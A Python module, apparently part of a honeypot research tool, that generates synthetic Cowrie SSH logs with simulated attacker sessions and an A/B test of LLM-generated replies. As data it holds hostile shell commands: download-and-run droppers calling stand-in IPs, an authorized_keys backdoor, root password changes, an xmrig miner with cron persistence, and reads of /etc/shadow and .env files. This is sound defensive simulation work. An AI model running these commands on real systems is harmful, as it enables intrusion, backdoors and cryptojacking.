from __future__ import annotations

import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

from honeylab import SEED

SENSOR = "synthetic-demo"
COUNTRIES = [
    ("CN", "China", 22), ("US", "United States", 16), ("NL", "The Netherlands", 9),
    ("DE", "Germany", 8), ("IN", "India", 8), ("SG", "Singapore", 7), ("BR", "Brazil", 6),
    ("VN", "Vietnam", 6), ("RU", "Russia", 5), ("KR", "South Korea", 5), ("FR", "France", 4),
    ("ID", "Indonesia", 4),
]
PASSWORDS = ["123456", "admin", "password", "root123", "1qaz2wsx", "P@ssw0rd", "12345678",
             "qwerty", "test", "ubuntu", "admin123", "abc123", "toor", "changeme"]
USERS = ["root"] * 12 + ["admin", "admin", "ubuntu", "test", "oracle", "postgres", "user", "git"]
CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh2_1.11.0", "SSH-2.0-PUTTY", "SSH-2.0-paramiko_3.4.0"]
KINDS = [("fingerprint", 34, 1.0), ("recon", 18, 1.5), ("dropper", 17, 0.8),
         ("persist", 17, 0.6), ("miner", 9, 1.2), ("human", 5, 9.0)]


def script(kind: str, rng: random.Random) -> list[str]:
    ip = f"203.0.113.{rng.randint(1, 254)}"
    name = rng.choice(["bins", "x86", "sshd", "update", "kworker"])
    if kind == "fingerprint":
        return rng.choice([
            ["uname -s -v -n -r -m"], ["uname -a"], ["uname -a; nproc"],
            ["echo -e '\\x6F\\x6B'"], ["cat /proc/cpuinfo | grep name | wc -l", "uname -m"],
        ])
    if kind == "recon":
        pool = ["uname -a", "whoami", "cat /proc/cpuinfo | grep name | head -n 1", "free -m",
                "df -h", "w", "ps aux", "cat /etc/passwd", "ifconfig", "netstat -tulpn", "lscpu",
                "crontab -l", "ls -la /root", "?hostnamectl", "?journalctl -n 20",
                "?docker ps", "?ss -tulpn", "history"]
        return rng.sample(pool, rng.randint(5, 11))
    if kind == "dropper":
        url = f"http://{ip}/{name}.sh"
        return rng.choice([
            [f"cd /tmp || cd /var/run; wget {url}; chmod 777 {name}.sh; sh {name}.sh; "
             f"rm -rf {name}.sh"],
            ["cd /tmp", f"curl -O {url}", f"chmod +x {name}.sh", f"./{name}.sh", "rm -rf *.sh"],
            ["enable", "system", "shell", "sh", "/bin/busybox MIRAI",
             f"cd /tmp; /bin/busybox wget {url} -O - | sh"],
        ])
    if kind == "persist":
        key = "AAAAB3NzaC1yc2E" + "".join(rng.choices("abcXYZ0123456789+/", k=80))
        password = "".join(rng.choices("abcdefXYZ123", k=12))
        return [
            "cd ~; chattr -ia .ssh; lockr -ia .ssh",
            f'cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa {key} k">>.ssh/authorized_keys '
            "&& chmod -R go= ~/.ssh && cd ~",
            "cat /proc/cpuinfo | grep name | wc -l",
            f'echo "root:{password}"|chpasswd|bash',
            *rng.sample(["w", "uname -m", "top", "uname", "whoami", "crontab -l"], 3),
        ]
    if kind == "miner":
        return [
            "nproc", "?nvidia-smi -q", "pkill -9 xmrig; pkill -9 kinsing",
            f"cd /var/tmp && wget http://{ip}/xmrig.tar.gz && tar xzf xmrig.tar.gz",
            "chmod +x xmrig", f"nohup ./xmrig -o stratum+tcp://{ip}:3333 --donate-level 1 &",
            '(crontab -l; echo "*/5 * * * * /var/tmp/xmrig") | crontab -',
        ][rng.randint(0, 2):]
    pool = ["ls", "cd /opt/backup", "ls -la", "cat backup.conf", "cat /root/notes.txt",
            "cat /etc/shadow", "?mysql -u backup -p shop_prod", "cat /var/www/shop/.env",
            "ssh backup@10.20.0.15", "ping -c 3 10.20.0.12", "?ansible --version",
            "?htop", "find / -name '*.sql.gz'", "history -c", "?kubectl get pods"]
    return ["whoami", "pwd", *rng.sample(pool, rng.randint(4, 12))]


class _Session:
    def __init__(self, rng: random.Random, at: datetime, source: tuple[str, str, str]) -> None:
        self.rng, self.start, self.now = rng, at, at
        self.ip, self.code, self.country = source
        self.sid = f"{rng.getrandbits(48):012x}"
        self.events: list[tuple[datetime, dict[str, Any]]] = []

    def emit(self, eventid: str, **data: Any) -> None:
        self.events.append((self.now, {
            "eventid": eventid, "session": self.sid, "src_ip": self.ip, "sensor": SENSOR,
            "protocol": "ssh", "timestamp": self.now.strftime("%Y-%m-%dT%H:%M:%S.%fZ"), **data,
        }))

    def wait(self, mean: float) -> None:
        self.now += timedelta(seconds=self.rng.expovariate(1 / mean) + 0.05)

    def play(self, in_ab: bool, effect: float) -> list[tuple[datetime, dict[str, Any]]]:
        rng = self.rng
        self.emit("cowrie.session.connect", src_port=rng.randint(1024, 65000), dst_port=2222,
                  demo_country_code=self.code, demo_country=self.country)
        client = rng.choice(CLIENTS)
        self.emit("cowrie.client.version", version=client)
        self.emit("cowrie.client.kex", hassh=hashlib.md5(client.encode()).hexdigest())
        for _ in range(rng.choice([0, 0, 1, 1, 2, 4])):
            self.wait(1.0)
            self.emit("cowrie.login.failed", username=rng.choice(USERS),
                      password=rng.choice(PASSWORDS))
        if rng.random() < 0.72:
            self.wait(0.8)
            self.emit("cowrie.login.success", username=rng.choice(USERS),
                      password=rng.choice(PASSWORDS))
            if rng.random() < 0.9:
                self.commands(in_ab, effect)
        self.wait(1.0)
        ms = int((self.now - self.start).total_seconds() * 1000)
        self.emit("cowrie.session.closed", duration_ms=ms)
        return self.events

    def commands(self, in_ab: bool, effect: float) -> None:
        rng, group = self.rng, None
        if in_ab:
            digest = hashlib.sha256(b"honeylab-ab:" + self.sid.encode()).digest()
            group = "B" if digest[0] & 1 else "A"
            self.emit("honeylab.ab.assign", ab_group=group)
        kind, _, pause = rng.choices(KINDS, [w for _, w, _ in KINDS])[0]
        queue, extended = script(kind, rng), False
        while queue:
            raw = queue.pop(0)
            cmd = raw.removeprefix("?")
            self.wait(pause)
            self.emit("cowrie.command.input", input=cmd)
            if "wget" in cmd or "curl" in cmd:
                url = next((w.rstrip(";") for w in cmd.split() if w.startswith("http")), "")
                self.emit("cowrie.session.file_download.failed", url=url)
            if cmd == raw:
                continue
            self.emit("honeylab.command.unknown", input=cmd)
            if group != "B":
                self.emit("cowrie.command.failed", input=cmd)
                continue
            status = rng.choices(["cache", "llm", "fallback"], [55, 41, 4])[0]
            latency = {"cache": rng.randint(3, 15), "fallback": 1705,
                       "llm": min(max(int(rng.gauss(950, 220)), 300), 1700)}[status]
            self.now += timedelta(milliseconds=latency)
            self.emit("honeylab.llm.response", input=cmd, status=status, latency_ms=latency,
                      reason="deadline" if status == "fallback" else "", output="(synthetic)")
            if not extended and status != "fallback" and rng.random() < effect:
                extended = True
                queue += script("recon", rng)


def generate(
    folder: Path, *, n_sessions: int = 1500, days: int = 16, ab_from_day: int = 7,
    ab_effect: float = 0.0, seed: int = SEED, end: datetime | None = None,
) -> int:
    rng = random.Random(seed)
    end = end or datetime.now(timezone.utc).replace(minute=0, second=0, microsecond=0)
    start = end - timedelta(days=days)
    weights = [w for *_, w in COUNTRIES]
    sources = []
    for block in ("192.0.2", "198.51.100", "203.0.113"):
        for host in rng.sample(range(1, 255), 90):
            code, country, _ = rng.choices(COUNTRIES, weights)[0]
            sources.append((f"{block}.{host}", code, country))
    lines: list[tuple[datetime, dict[str, Any]]] = []
    for _ in range(n_sessions):
        at = start + timedelta(seconds=rng.uniform(0, days * 86400 - 1200))
        in_ab = at >= start + timedelta(days=ab_from_day)
        lines += _Session(rng, at, rng.choice(sources)).play(in_ab, ab_effect)
    lines.sort(key=lambda x: x[0])
    by_day: dict[str, list[str]] = {}
    for ts, event in lines:
        by_day.setdefault(ts.date().isoformat(), []).append(json.dumps(event))
    folder.mkdir(parents=True, exist_ok=True)
    last = max(by_day)
    for day, rows in by_day.items():
        name = "cowrie.json" if day == last else f"cowrie.json.{day}"
        (folder / name).write_text("\n".join(rows) + "\n", encoding="utf-8")
    return len(lines)
